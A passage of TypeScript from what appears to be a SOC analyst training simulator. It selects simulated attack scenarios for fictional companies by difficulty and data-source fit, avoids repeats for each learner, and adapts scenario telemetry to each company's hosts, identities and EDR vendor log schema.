  // it does not affect selection.
  windows_security: ["ad", "sysmon", "edr"],   // DC/Windows Security events via the AD channel
  ids:              ["firewall", "ids"],        // an IPS signature is an NGFW/firewall-class source
  linux_audit:      ["edr", "sysmon"],          // auditd shipped by the endpoint agent
  email_gateway:    ["o365", "gws"],
  sharepoint:       ["o365"],                   // SharePoint/OneDrive audit arrives through the M365 unified audit log
  waf:              ["firewall", "cloudtrail"],  // WAF is an edge/firewall-class device
  web_server:       ["firewall", "edr"],         // every estate runs web servers behind its edge
  app_log:          ["firewall", "edr"],         // ...and the applications behind them, which write their own logs
  db_monitor:       ["edr", "cloudtrail"],       // database activity monitoring
  cloud_azure:      ["o365", "cloudtrail"],
  vcs:              ["cloudtrail"],              // GitHub/source-control audit trail, alongside the cloud estate it deploys into
  // SIEM/SOAR correlation + automation meta-events are produced by the platform
  // itself, so they are "available" wherever the SIEM is (i.e. everywhere).
  siem: ["edr", "ad", "o365", "okta", "cloudtrail", "firewall", "vpn", "dns", "proxy", "gws", "sysmon"],
  soar: ["edr", "ad", "o365", "okta", "cloudtrail", "firewall", "vpn", "dns", "proxy", "gws", "sysmon"],
};

function companySources(companyId: string): string[] {
  const profile = COMPANY_PROFILES.find(c => c.id === companyId);
  return profile?.architecture.sources ?? [];
}

function sourceAvailable(src: string, sources: string[]): boolean {
  const accepted = SOURCE_ALIASES[src] ?? [src];
  return accepted.some(a => sources.includes(a));
}

/** Fraction of the story's events whose source exists in the company architecture */
function sourceFitRatio(s: AttackStory, sources: string[]): number {
  if (s.events.length === 0) return 0;
  const ok = s.events.filter(e => sourceAvailable(e.source, sources)).length;
  return ok / s.events.length;
}

/**
 * Which complexity tiers a chosen dashboard difficulty draws from. Easy is
 * restricted to "foundation" ONLY - a brand-new student's very first attacks
 * must never include lateral movement, credential theft, or a cloud pivot.
 * Medium opens up to "core" as well; Hard is the full kill-chain pool.
 */
const COMPLEXITY_FOR_DIFFICULTY: Record<"easy" | "medium" | "hard", StoryComplexity[]> = {
  easy:   ["foundation"],
  medium: ["foundation", "core"],
  hard:   ["advanced"],
};

/**
 * `solo` is the single-player dashboard's pool: Team Training's extra stories are out from the start, not
 * filtered afterwards, because the size thresholds below choose what a thin pool broadens to. Filtering
 * later would leave them counted, and QuantumBank's Hard would stop reaching its core stories.
 */
export function storiesForCompany(companyId: string, difficulty?: "easy" | "medium" | "hard", solo: boolean | "team" = false): AttackStory[] {
  // "team" is Team Training's pool: its own stories only, never one the single-player dashboard deals. false is the
  // whole catalog (catalog checks and QA), true the single-player dashboard's.
  const pool = (solo === "team" ? ATTACK_STORIES.filter(s => s.teamOnly)
    : solo ? ATTACK_STORIES.filter(s => !s.teamOnly && (!s.soloCompanies || s.soloCompanies.includes(companyId))) : ATTACK_STORIES)
    // A story whose machine runs an OS the company has no machine of is not dealt there.
    .filter(s => storyOsFitsCompany(s, companyId));
  const sources = companySources(companyId);
  const explicit = (s: AttackStory) => s.companies ? s.companies.includes(companyId) : null;

  const pick = (allowedComplexity: StoryComplexity[] | null): AttackStory[] => {
    const complexityOk = (s: AttackStory) => !allowedComplexity || allowedComplexity.includes(s.complexity);
    // Strict pass: every event's source is available
    const strict = pool.filter(s => { if (!complexityOk(s)) return false; const e = explicit(s); return e !== null ? e : sourceFitRatio(s, sources) === 1; });
    if (strict.length >= 4) return strict;
    // Relaxed pass: ≥80% of events fit (keeps enough variety for Okta-only shops)
    const relaxed = pool.filter(s => { if (!complexityOk(s)) return false; const e = explicit(s); return e !== null ? e : sourceFitRatio(s, sources) >= 0.8; });
    if (relaxed.length >= 3) return relaxed;
    // Fallback within the requested complexity tier: never leave a company without attacks
    const withinComplexity = pool.filter(s => complexityOk(s) && explicit(s) !== false);
    if (withinComplexity.length > 0) return withinComplexity;
    // Last resort: ignore the tier rather than showing no attack.
    return pool.filter(s => explicit(s) !== false);
  };

  let result = pick(difficulty ? COMPLEXITY_FOR_DIFFICULTY[difficulty] : null);
  // Hard is advanced-only; when a company's advanced-fit pool is thin, broaden to
  // include 'core' so "hard" isn't a tiny loop of the same incidents (e.g. QuantumBank
  // had only 4 advanced-fit stories, RocketStack 8). Keeps hard rich where it already is.
  if (difficulty === "hard" && result.length < 8) result = pick(["advanced", "core"]);
  return result;
}

// ── Anti-repeat memory ────────────────────────────────────────────────────────

/** A story's template family: its own id when it is not a variant. */
export const familyOf = (s: Pick<AttackStory, "id" | "family">) => s.family ?? s.id;
let FAMILY_BY_ID: Map<string, string> | null = null;
/** The family of a story id (a recorded id of a story no longer in the catalog is its own family). */
export function familyOfId(id: string): string {
  FAMILY_BY_ID ??= new Map(ATTACK_STORIES.map(s => [s.id, familyOf(s)]));
  return FAMILY_BY_ID.get(id) ?? id;
}
/**
 * One story from a pool, family first: every family is as likely as a single story, then one of its variants.
 * With no families in the pool this is the plain uniform draw on the same random stream (seeds replay as before).
 */
export function pickInFamilies<T extends Pick<AttackStory, "id" | "family">>(pool: T[], rnd: () => number): T {
  const fams = [...new Set(pool.map(familyOf))];
  const f = fams[Math.floor(rnd() * fams.length) % fams.length];
  const members = pool.filter(s => familyOf(s) === f);
  return members.length === 1 ? members[0] : members[Math.floor(rnd() * members.length) % members.length];
}

/** One item, by weight (a weight of 0 is never drawn unless every weight is 0). */
function pickWeighted<T>(items: T[], weight: (x: T) => number, rnd: () => number): T {
  const w = items.map(weight);
  const total = w.reduce((a, b) => a + b, 0);
  if (!(total > 0)) return items[Math.floor(rnd() * items.length) % items.length];
  let r = rnd() * total;
  for (let i = 0; i < items.length; i++) { r -= w[i]; if (r < 0) return items[i]; }
  return items[items.length - 1];
}

/** How much less likely a story is when its kind of attack was among the learner's last three deals (ENG-003). */
export const RECENT_KIND_WEIGHT = 0.3;

/**
 * The stories the next solo deal draws from, and their weights (pickSoloStory; exported for the deal gates).
 * `recent` is the learner's deal history, newest first, one entry per deal (dealHistory.ts); `own` the stories this
 * training already dealt.
 *
 * ENG-002 / VAR-001 / VAR-A01, a shuffle bag per learner x company x level that reads recency, not totals (stories
 * are shared between companies and levels, so a total counted on another company says nothing about this pool):
 *  - never a story this training already dealt, unless the pool holds nothing else;
 *  - a story of the pool never dealt to the learner comes first (a template family not met yet before it);
 *  - once every story was dealt, only the half of the pool met longest ago: no story within floor(P/2) deals of
 *    its own last deal in this pool, whatever happened on other companies;
 *  - inside that half, the stories dealt the fewest times (on one company x level this keeps the plain bag: first
 *    repeat at deal P+1, no story dealt more than ceil(D/P) times).
 *
 * ENG-003, inside the eligible set only (never repeat a story to rotate the kind): never the kind of attack of
 * the last deal while another kind is left, and the kinds of the last three deals weigh RECENT_KIND_WEIGHT.
 */
export function soloDrawPool(candidates: AttackStory[], recent: string[], own: string[] = []): { pool: AttackStory[]; weight: (s: AttackStory) => number } {
  const fresh = candidates.filter(s => !own.includes(s.id));
  const cands = fresh.length ? fresh : candidates;
  const ids = new Set(candidates.map(s => s.id));
  const mine = recent.filter(id => ids.has(id));
  const count = new Map<string, number>();
  const lastAt = new Map<string, number>();
  mine.forEach((id, i) => { count.set(id, (count.get(id) ?? 0) + 1); if (!lastAt.has(id)) lastAt.set(id, i); });
  const unseen = cands.filter(s => !lastAt.has(s.id));
  let pool: AttackStory[];
  if (unseen.length) {
    const metFamilies = new Set(recent.map(familyOfId));
    const newFamily = unseen.filter(s => !metFamilies.has(familyOf(s)));
    pool = newFamily.length ? newFamily : unseen;
  } else {
    // P stories hold P distinct last-deal positions, so at least ceil(P/2) of them sit at floor(P/2) or older.
    const gap = Math.floor(candidates.length / 2);
    const old = cands.filter(s => lastAt.get(s.id)! >= gap);
    const half = old.length ? old : cands;
    const least = Math.min(...half.map(s => count.get(s.id) ?? 0));
    pool = half.filter(s => (count.get(s.id) ?? 0) === least);
  }
  // A kind is the story's category and the attack it is a variant of (storyThemes: an AI help-desk voice reset
  // is also an identity takeover).
  const themesOf = (list: string[]) => new Set(list.flatMap(id => storyThemes(id)));
  const last = themesOf(recent.slice(0, 1)), lastThree = themesOf(recent.slice(0, 3));
  const otherKind = pool.filter(s => !storyThemes(s.id).some(t => last.has(t)));
  if (otherKind.length) pool = otherKind;
  const weight = (s: AttackStory) => (storyThemes(s.id).some(t => lastThree.has(t)) ? RECENT_KIND_WEIGHT : 1);
  return { pool, weight };
}

/**
 * The single-player draw over a company's candidates, given the learner's deal history (newest first, one entry
 * per deal) and this training's own deals: soloDrawPool's eligible stories, a family as likely as a single story,
 * then one of its variants, each by weight. Pure: the server (/api/dashboard/shift) passes the learner's recorded
 * history and a seeded rnd.
 */
export function pickSoloStory(candidates: AttackStory[], recent: string[], rnd: () => number, own: string[] = []): AttackStory {
  const { pool, weight } = soloDrawPool(candidates, recent, own);
  const fams = new Map<string, AttackStory[]>();
  for (const s of pool) fams.set(familyOf(s), [...(fams.get(familyOf(s)) ?? []), s]);
  const members = pickWeighted([...fams.values()], m => Math.max(...m.map(weight)), rnd);
  return members.length === 1 ? members[0] : pickWeighted(members, weight, rnd);
}

// ── Victim variation ──────────────────────────────────────────────────────────

// Non-human accounts never become a story's victim (a badge reader reading phish mail,
// "cyberark.svc" browsing to a fake update page), nor do role and decoy mailboxes: a canary
// account in use changes the whole analysis, and a shared desk or DBA mailbox has no person
// behind a display name. One rule with the named-organization swap (team/tenant.ts): it.admin
// was a service account there and a victim here (Sdema review K7). A user without "@" (an
// anonymous chat session id) is not a person of the company and is never re-homed
// (isNonHumanAccount / isRehomeablePerson, src/lib/sim/nonHuman.ts).

/** The account every story's CloudTrail rows are authored under (the emitter's default): each company reads its own. */
const AUTHORED_AWS_ACCOUNT = "418772153604";

// Department words authored next to a host ("the HR workstation WS-HR-1142"): after a
// host swap they must still describe the host named - "developer workstation WS-MKT-3301"
// is wrong, so the department word goes when the new host's naming says otherwise.
const ROLE_HOST: [RegExp, RegExp][] = [
  [/^HR$/i, /-HR-/i], [/^finance$/i, /-(FIN|ACC|TRADE|RISK)-/i], [/^(engineering|developer|dev)$/i, /-(ENG|DEV)-/i],
  [/^marketing$/i, /-MKT-/i], [/^sales$/i, /-(SALES|SLS)-/i],
];
function fixRoleWords(text: string): string {
  return text.replace(/\b(HR|finance|engineering|developer|dev|marketing|sales) (workstation|laptop|machine|PC|desktop)( [A-Z]{2,6}-[A-Z0-9-]{2,})/gi,
    (m, role: string, noun: string, host: string) => {
      const rule = ROLE_HOST.find(([r]) => r.test(role));
      return rule && !rule[1].test(host) ? `${noun}${host}` : m;
    });
}

/**
 * Every OTHER demo company's identity → this company's (domain, SharePoint tenant, brand,
 * realm). Pass `others` to limit the swap to some companies.
 */
function otherTenantPairs(companyId: string, others: string[] = Object.keys(COMPANY_ASSETS)): [string, string][] {
  const pairs: [string, string][] = [];
  const brandOf = (id: string) => (COMPANY_PROFILES.find(c => c.id === id)?.name ?? id).split(/\s+/)[0];
  const stemOf = (id: string) => (COMPANY_ASSETS[id]?.domain ?? id).split(".")[0];
  const me = { brand: brandOf(companyId), stem: stemOf(companyId), domain: COMPANY_ASSETS[companyId].domain, netbios: COMPANY_ASSETS[companyId].netbios };
  for (const other of others) {
    if (other === companyId || !COMPANY_ASSETS[other]) continue;
    const o = { brand: brandOf(other), stem: stemOf(other), domain: COMPANY_ASSETS[other].domain, netbios: COMPANY_ASSETS[other].netbios };
    pairs.push(
      [`DC=${o.domain.split(".").join(",DC=")}`, `DC=${me.domain.split(".").join(",DC=")}`],
      [o.domain, me.domain],
      [`${o.stem}.sharepoint.com`, `${me.stem}.sharepoint.com`],
      [`${o.stem}-my.sharepoint.com`, `${me.stem}-my.sharepoint.com`],
      [o.brand, me.brand],
      [o.brand.toLowerCase(), me.brand.toLowerCase()],
      [o.brand.toUpperCase(), me.netbios],
      [o.brand.charAt(0) + o.brand.slice(1).toLowerCase(), me.brand],
    );
    if (o.netbios !== o.brand.toUpperCase()) pairs.push([o.netbios, me.netbios]);
    // Tenant identifiers the native records derive per company (Entra tenant / Azure subscription,
    // the Zscaler egress): a story authored with one tenant's ids reads as this tenant's.
    const ot = makeCtx(other), mt = makeCtx(companyId);
    // The other tenant's derived Zscaler egress can be the very address of its office (NexaCorp's is 192.0.2.150):
    // that address is the office egress, and on this company it becomes this company's office egress, the one
    // instantiateStory gives the row's own src_ip. Mapping it to the derived egress instead split one address in
    // two (an Entra ActorIpAddress 192.0.2.46 under a row from 192.0.2.220).
    const otEgress = testNetIp(ot, `${other}:egress`);
    const meOffice = COMPANY_ASSETS[companyId].office?.ip;
    const mtEgress = otEgress === COMPANY_ASSETS[other].office?.ip && meOffice ? meOffice : testNetIp(mt, `${companyId}:egress`);
    pairs.push(
      [ot.tenant.azureTenantId, mt.tenant.azureTenantId],
      [ot.tenant.azureSubscriptionId, mt.tenant.azureSubscriptionId],
      [ot.tenant.azureSubscriptionId.toUpperCase(), mt.tenant.azureSubscriptionId.toUpperCase()],
      [ot.tenant.awsAccountId, mt.tenant.awsAccountId],
      [otEgress, mtEgress],
    );
  }
  return pairs;
}

/** A company's host-name code (SRV-NXC-DC01 → NXC, SRV-QB-ADMIN01 → QB), from its own hosts. */
function hostCodeOf(events: TelemetryEvent[]): string | undefined {
  const counts = new Map<string, number>();
  for (const e of events) {
    const m = e.hostname ? /^(?:SRV|SVR|WKS|WS|LT|LAP)-([A-Z]{2,5})-/.exec(e.hostname) : null;
    if (m) counts.set(m[1], (counts.get(m[1]) ?? 0) + 1);
  }
  return [...counts].sort((a, b) => b[1] - a[1])[0]?.[0];
}

/**
 * Another company's ordinary logs, re-homed to `companyId`: its people, domain, brand,
 * realm and host-name code become this company's (a named-organization exercise borrows
 * the AWS / PAM noise its template lacks - never an attack, never another tenant's name).
 */
export function rehomeEvents(events: TelemetryEvent[], fromCompany: string, companyId: string, companyEvents: TelemetryEvent[]): TelemetryEvent[] {
  if (!COMPANY_ASSETS[companyId]) return events;
  const pairs = otherTenantPairs(companyId, [fromCompany]);
  const from = hostCodeOf(events), to = hostCodeOf(companyEvents);
  if (from && to && from !== to) pairs.push([`-${from}-`, `-${to}-`]);
  const clean = pairs.filter(([f, t]) => f && t && f !== t).sort((a, b) => b[0].length - a[0].length);
  return events.map(e => deepReplace(e, clean) as TelemetryEvent);
}

/** The stories a dashboard difficulty draws from, by complexity tier alone (no company fit). */
export function storiesForTier(difficulty: "easy" | "medium" | "hard", broaden = false): AttackStory[] {
  const tiers: StoryComplexity[] = difficulty === "hard" && broaden ? ["advanced", "core"] : COMPLEXITY_FOR_DIFFICULTY[difficulty];
  return ATTACK_STORIES.filter(s => tiers.includes(s.complexity));
}

/** Deep string-replace across every value of a raw object (recurses arrays/objects). */
function deepReplace(value: unknown, pairs: [string, string][]): unknown {
  if (typeof value === "string") {
    let out = value;
    for (const [from, to] of pairs) if (from && out.includes(from)) out = out.split(from).join(to);
    return out;
  }
  if (Array.isArray(value)) return value.map(v => deepReplace(v, pairs));
  if (value && typeof value === "object") {
    const o: Record<string, unknown> = {};
    for (const [k, v] of Object.entries(value)) o[k] = deepReplace(v, pairs);
    return o;
  }
  return value;
}

// ── EDR vendor namespace normalisation (L-03) ────────────────────────────────
// The attack corpus is authored almost entirely on CrowdStrike's rich schema. When
// it lands on a company that runs a DIFFERENT EDR, the vendor-namespaced raw keys
// (crowdstrike.*) are a dead giveaway - on a SentinelOne shop every crowdstrike.*
// event IS the attack, and the field itself is invalid for that vendor. All the real
// evidence lives in the structured process/file fields (rendered by the feed, kept
// untouched here), so we reshape the raw block to the TARGET vendor's small,
// baseline-matching convention: drop foreign-vendor keys, keep the vendor-neutral
// (ECS) keys, and add the handful of target-vendor keys the company's own baseline +
// authored attacks actually use. Nothing is invented - every emitted key already
// appears in that company's feed.
type EdrNs = "crowdstrike" | "s1" | "sophos" | "mde";
const ANY_EDR_NS = /^(crowdstrike|s1|sophos|mde|cortex)\./;
// When reshaping to another vendor we keep only the small set of vendor-NEUTRAL keys
// the target companies' own EDR events actually use (evidence lives in the structured
// process/file fields). This also drops vendor-flavoured "neutral" keys like
// event.provider:"Microsoft Defender ATP" / event.dataset:"DeviceProcessEvents" that
// would otherwise out a Defender-authored event on a SentinelOne/Sophos shop.
const KEEP_NEUTRAL_PREFIX = /^(process|file|threat|source|destination|network|dns|usb|user|host|registry|url|http)\./;
// Task Scheduler facts are the event itself, not vendor convention - kept across a reshape.
const KEEP_NEUTRAL_EXACT = new Set(["action_result", "quarantine.status", "policy.name", "event.action", "event.outcome", "event.category",
  "TaskName", "TaskExecCommand", "TaskAuthor", "TaskContent", "task.name", "task.path"]);
// EDR product names that appear in prose/raw values - mapped to the company's own EDR
// so a description like "CrowdStrike Falcon killed…" can't out the attack elsewhere.
const EDR_PRODUCT_NAMES = [
  "Microsoft Defender for Endpoint", "Microsoft Defender ATP", "Microsoft Defender", "Defender for Endpoint",
  "CrowdStrike Falcon Elite", "CrowdStrike Falcon", "SentinelOne Singularity",
  "Sophos Intercept X", "Cortex XDR", "Carbon Black",
  "CrowdStrike", "SentinelOne", "Sophos", "Falcon", "Defender",
];

function edrNsOfVendor(vendor?: string): EdrNs | null {
  const v = (vendor ?? "").toLowerCase();
  if (v.includes("crowdstrike") || v.includes("falcon")) return "crowdstrike";
  if (v.includes("sentinelone") || v.includes("singularity")) return "s1";
  if (v.includes("sophos")) return "sophos";
  if (v.includes("defender") || v === "mde") return "mde";
  return null;
}
function edrNsOfKeys(raw?: Record<string, unknown>): EdrNs | null {
  for (const k of Object.keys(raw ?? {})) {
    if (k.startsWith("crowdstrike.")) return "crowdstrike";
    if (k.startsWith("s1.")) return "s1";
    if (k.startsWith("sophos.")) return "sophos";
    if (k.startsWith("mde.")) return "mde";
  }
  return null;
}

// SentinelOne Deep Visibility eventType values (authentic - the console shows these).
const S1_EVENT_TYPE: Record<string, string> = {
  process_create: "Process Creation", file_create: "File Creation",
  net_connection: "IP Connect", av_detection: "Threats", detection: "Threats",
};
const SOPHOS_EVENT_TYPE: Record<string, string> = {
  process_create: "Process", file_create: "File", file_modify: "File",
  net_connection: "Network", av_detection: "Malware", detection: "Malware",
};
function edrAction(e: TelemetryEvent): string {
  const r = String(e.raw?.["action_result"] ?? "").toLowerCase();
  if (r.includes("kill")) return "kill";
  if (r.includes("block") || r.includes("quarantin")) return "quarantine";
  return "detect_only";
}

/** Rebuild an EDR event's raw block in `target`'s convention (see comment above). */
function reshapeEdrRaw(e: TelemetryEvent, target: EdrNs): Record<string, unknown> {
  const src = e.raw ?? {};
  const neutral: Record<string, unknown> = {};        // only whitelisted neutral keys
  for (const [k, v] of Object.entries(src)) if (KEEP_NEUTRAL_PREFIX.test(k) || KEEP_NEUTRAL_EXACT.has(k)) neutral[k] = v;

  const et = e.event_type ?? "";
  const isDetection = e.is_detection === true || /detection|threat|malware|ransom/i.test(et);
  const block: Record<string, unknown> = {};
  // A script the PowerShell engine was asked to run (Falcon ScriptControlScanTelemetry): Defender records the
  // commands it invoked (DeviceEvents PowerShellCommand), never a "GeneralEvent".
  const scriptScan = String(src["crowdstrike.event_simpleName"] ?? "") === "ScriptControlScanTelemetry";
  if (scriptScan && target === "mde") {
    const cmd = scriptCommands(String(src["crowdstrike.ScriptContent"] ?? ""))[0];
    block["ActionType"] = "PowerShellCommand";
    if (cmd) block["AdditionalFields"] = JSON.stringify({ Command: cmd });
    if (e.hostname) block["DeviceName"] = e.hostname.toLowerCase();
  } else if (target === "crowdstrike") {
    // Map each telemetry kind to its real FDR event_simpleName - never DetectionSummaryEvent
    // for a non-detection (a file write mislabelled that way renders as a spurious alert).
    block["crowdstrike.event_simpleName"] = isDetection ? "DetectionSummaryEvent"
      : et === "process_create" || et === "scheduled_task" || et === "service_install" ? "ProcessRollup2"
      : et === "net_connection" ? "NetworkConnectIP4"
      : et === "dns_query" ? "DnsRequest"
      : et === "registry_set" ? "AsepValueUpdate"
      : et === "file_create" || et === "file_modify" ? "NewExecutableWritten"
      : "ProcessRollup2";
    if (e.severity) block["crowdstrike.SeverityName"] = e.severity.toUpperCase();
  } else if (target === "s1") {
    // Authentic SentinelOne Deep Visibility / threatInfo schema (no invented flat keys).
    block["s1.eventType"] = S1_EVENT_TYPE[et] ?? (isDetection ? "Threats" : "Indicators");
    if (e.hostname) block["s1.agent.computerName"] = e.hostname;
    if (isDetection) {
      // The threat's file, never a placeholder name (the S1 module falls back to the file itself).
      const tn = String(src["threat.name"] ?? "");
      if (tn) block["s1.threat.threatName"] = tn;
      // TSA-064: the verdict follows the agent policy (s1Verdict), the same rule the engine's own S1 alerts use:
      // a detect-only alert under Protect is "suspicious" and leaves its classification to the S1 module; a
      // killed or quarantined one is "malicious" Malware.
      const mitigated = edrAction(e) !== "detect_only";
      block["s1.threat.confidenceLevel"] = s1ConfidenceLevel(mitigated);
      block["s1.threat.mitigationStatus"] = mitigated ? "mitigated" : "not_mitigated";
      if (mitigated) {
        block["s1.threat.classification"] = "Malware";
        block["s1.detection.classification"] = "Malware";
      }
    }
    // Non-detection Deep Visibility telemetry carries no classification - stamping
    // "Benign" on a story's malicious PowerShell told the analyst the answer (wrongly).
  } else if (target === "sophos") {
    block["sophos.event_type"] = SOPHOS_EVENT_TYPE[et] ?? (isDetection ? "Malware" : "Event");
    // A file-change alert names no malware: a fixed family name would read as an antivirus verdict.
    block["sophos.detection_name"] = isDetection ? (String(src["threat.name"] ?? "") || (/^file_/.test(et) ? "none" : "Troj/Agent-A")) : "none";
    if (isDetection) block["sophos.action"] = edrAction(e);
  } else {
    // Authentic Microsoft Defender Advanced-Hunting columns.
    block["ActionType"] = et === "process_create" ? "ProcessCreated"
      : et === "net_connection" ? "ConnectionSuccess"
      : et === "file_create" ? "FileCreated"
      : isDetection ? "AlertRaised" : "GeneralEvent";
    if (e.hostname) block["DeviceName"] = e.hostname.toLowerCase();
    if (isDetection) {
      block["mde.AlertTitle"] = String(src["threat.name"] ?? src["malware.name"] ?? "") || "Suspicious activity detected";
      Object.assign(block, ecsTechnique(e.mitre_technique));
    }
  }
  // The authored vendor's keys carried the evidence; where the target EDR has no native
  // record for this event (Sophos on Linux, …) the legacy view shows the raw block - so the
  // structured facts go in as neutral ECS fields, never an empty record.
  const ecs: Record<string, unknown> = {};
  const put = (k: string, v: unknown) => { if (v !== undefined && v !== null && v !== "" && neutral[k] === undefined) ecs[k] = v; };
  put("host.name", e.hostname); put("user.name", e.process?.user ?? e.user_email?.split("@")[0]);
  put("process.name", e.process?.name); put("process.executable", e.process?.path); put("process.command_line", e.process?.cmdline);
  put("process.pid", e.process?.pid); put("process.parent.name", e.process?.parent_name);
  put("process.hash.sha256", e.process?.hash?.sha256);
  if (scriptScan) {
    // The PowerShell host that ran the script and the process that started it, in the neutral fields every EDR reads.
    const drive = (p: unknown) => (typeof p === "string" ? p.replace(/^\\Device\\HarddiskVolume\d+\\/i, "C:\\") : undefined);
    const image = drive(src["crowdstrike.ImageFileName"]);
    put("process.executable", image); put("process.name", image?.split("\\").pop());
    put("process.command_line", src["crowdstrike.CommandLine"]);
    put("process.parent.name", drive(src["crowdstrike.ParentImageFileName"])?.split("\\").pop());
  }
  put("file.path", e.file?.path); put("file.hash.sha256", e.file?.sha256); put("file.size", e.file?.size);
  put("url.full", e.network?.url); put("destination.ip", e.dst_ip); put("destination.port", e.dst_port);
  put("registry.path", e.registry?.path); put("registry.value", e.registry?.value);
  // A registry record names the process that wrote the value (Falcon's FileName on AsepValueUpdate,
  // Defender's InitiatingProcessFileName, Sysmon's Image): the reshape keeps the writer (T3V-004).
  if (/^registry/.test(et) && typeof src["crowdstrike.FileName"] === "string") put("process.name", src["crowdstrike.FileName"]);
  for (const [k, v] of Object.entries(ecsTechnique(e.mitre_technique))) put(k, v);
  return { ...block, ...ecs, ...neutral };
}

/**
 * Adapt a shared attack story to the ACTIVE company so it reads as native telemetry,
 * not the same CrowdStrike chain under a new company name. ALWAYS applied. It rewrites
 * every company-identifying detail the story baked in for its author-company:
 *   • EDR vendor + raw schema  → the company's EDR (see reshapeEdrRaw above)
 *   • victim identity          → a user from the company roster (email + name forms)
 *   • email domain + NetBIOS   → the company's (catches DOMAIN\\user forms too)
 *   • hostnames                → the company's asset pool
 * across the banner, the description, the structured process/file fields, AND the raw
 * log - the last matters because the student is told to quote the raw exactly, so a
 * stale value there would be scored as fabricated evidence.
 */
/** A server name that says Linux / container platform. */
const LINUX_NAME = /(^|[-_])(lnx|linux|nix|k8s|k8snode|kube|ubuntu|rhel|centos|debian)([-_\d]|$)/i;
/** Servers with one job: only a story server with the same role may be mapped onto them. */
const SPECIALISED = new Set(["exchange", "k8s", "dc", "federation"]);
/** Roles a company's registry may lack: with no server of that role, the story's own name stays (an AD FS farm is not the file server). */
const KEEP_IF_ABSENT = new Set(["federation"]);
/** A server's role from its name (file, db, exchange, web, app, backup, erp, emr, wms, jump, k8s). */
function serverRole(h: string): string | undefined {
  const n = h.toLowerCase();
  if (/adfs|(^|[-_])fed([-_\d]|$)|federation/.test(n)) return "federation";
  if (/exch|mail/.test(n)) return "exchange";
  if (/k8s|kube/.test(n)) return "k8s";
  if (/(^|[-_])dc[-_]?\d*([^a-z]|$)/.test(n)) return "dc";
  if (/sql|(^|[-_])db/.test(n)) return "db";
  if (/(^|[-_])(fs|file|files|nas)([-_\d]|$)/.test(n)) return "file";
  if (/backup|bkp|(^|[-_])bak/.test(n)) return "backup";
  if (/(^|[-_])web|iis|www/.test(n)) return "web";
  if (/(^|[-_])(jmp|jump|adm|admin)([-_\d]|$)/.test(n)) return "jump";
  if (/erp|sap/.test(n)) return "erp";
  if (/emr|ehr|pacs/.test(n)) return "emr";
  if (/wms/.test(n)) return "wms";
  if (/(^|[-_])app/.test(n)) return "app";
  return undefined;
}
/** What OS a story shows a host running: Linux (auditd, unix paths) or Windows (Security log, Windows paths), else unknown. */
function serverOs(h: string, events: TelemetryEvent[]): "linux" | "windows" | undefined {
  const on = events.filter(e => e.hostname === h);
  if (on.some(e => e.source === "linux_audit" || /^\/(usr|bin|sbin|etc|home|opt|var|tmp)\//.test(e.process?.path ?? ""))) return "linux";
  if (on.some(e => e.source === "ad" || e.source === "windows_security" || e.source === "sysmon" || /^[a-z]:\\/i.test(e.process?.path ?? "") || /^[a-z]:\\/i.test(e.file?.path ?? ""))) return "windows";
  return LINUX_NAME.test(h) ? "linux" : undefined;
}

/** A host name that says it is a person's machine (laptop, desktop, workstation), whatever OS it runs. */
const WORKSTATION_NAME = /^(lap|ws|wks|lt|nb|desktop|laptop|macbook|mbp)([-_]|\d)/i;
/** A Windows network or remote-interactive logon (4624 / 4625 type 3 or 10): the account reached the machine from elsewhere. */
export function isRemoteLogon(e: TelemetryEvent): boolean {
  const t = String(e.authentication?.logon_type ?? e.raw?.["winlog.event_data.LogonType"] ?? "");
  return (e.event_type === "auth_success" || e.event_type === "auth_failure") && (t === "3" || t === "10");
}
/** The OS a story shows a host running, from any row on it (hostOs.ts); undefined when no row says. */
export function storyHostOs(h: string, events: TelemetryEvent[]): HostOs | undefined {
  return hostOsFromRows(h, events);
}
/** A story host that is a server (by name, or a Linux machine without a workstation name). */
function storyServerName(h: string, events: TelemetryEvent[]): boolean {
  return SERVER_NAME_A.test(h) || SERVER_NAME_B.test(h) || SERVER_NAME_C.test(h) ||
    (!WORKSTATION_NAME.test(h) && storyHostOs(h, events) === "linux");
}
const SERVER_NAME_A = /^(srv|svr|server|prod|db|web|app|sql|k8s|nix|lnx|linux|ubuntu|rhel|centos|debian|ip-\d)[-_]/i;
const SERVER_NAME_B = /[-_](srv|sql|fs|file|files|app|web|db|exch|adm|jmp|jump|emr|erp|wms|sap|linux|lnx|backup|bkp|bak|nas)[-_]?\d*$/i;
const SERVER_NAME_C = /[-_](srv|sql|fs|file|files|app|web|db|emr|erp|wms|sap|linux|lnx)\d*[-_]/i;

/**
 * Whether every machine the story shows running a given OS has a machine of that OS at the company
 * to land on: a Windows phishing story is never dealt to a company with no Windows desk, and a
 * Windows web server story never to a company that runs only Linux servers. Workstations count the
 * company's registry desks and its osSeats; servers its registry and infrastructure servers. A
 * domain controller and a story that brings its own servers are left to their own rules.
 */
const osFitMemo = new WeakMap<AttackStory, Map<string, boolean>>();
export function storyOsFitsCompany(s: AttackStory, companyId: string): boolean {
  const memo = osFitMemo.get(s) ?? osFitMemo.set(s, new Map()).get(s)!;
  const hit = memo.get(companyId);
  if (hit !== undefined) return hit;
  const fits = osFits(s, companyId);
  memo.set(companyId, fits);
  return fits;
}
function osFits(s: AttackStory, companyId: string): boolean {
  const assets = COMPANY_ASSETS[companyId];
  if (!assets) return true;
  const own = [...assets.hosts, ...(assets.infra ?? []).filter(h => !h.includes("."))];
  const isDc = (h: string) => h === assets.dc || /(^|[^a-z0-9])dc[-_]?\d*([^a-z]|$)/i.test(h);
  const companyServer = (h: string) => h === assets.fileServer || SERVER_NAME_A.test(h) || SERVER_NAME_B.test(h) || SERVER_NAME_C.test(h);
  const desks = new Set([...own.filter(h => !isDc(h) && !companyServer(h)), ...Object.values(assets.osSeats ?? {}).flat().map(x => x.host)]);
  const servers = own.filter(h => !isDc(h) && companyServer(h));
  const hosts = [...new Set(s.events.map(e => e.hostname).filter((h): h is string => !!h && !h.includes(".")))];
  return hosts.every(h => {
    if (isDc(h)) return true;
    const need = storyHostOs(h, s.events);
    if (!need) return true;
    if (storyServerName(h, s.events)) {
      if (s.ownServers) return true;
      if (KEEP_IF_ABSENT.has(serverRole(h) ?? "") && !servers.some(c => serverRole(c) === serverRole(h))) return true;
      // A Mac in a story is a laptop; a server story is Windows or Linux.
      return servers.some(c => companyHostOs(companyId, c) === need) || (need === "mac" && [...desks].some(c => companyHostOs(companyId, c) === "mac"));
    }
    return [...desks].some(c => companyHostOs(companyId, c) === need);
  });
}

// `rnd` draws the replacement victim: the dashboard's Math.random by default; the team
// timeline passes its seeded stream so a session seed always replays the same people.
/**
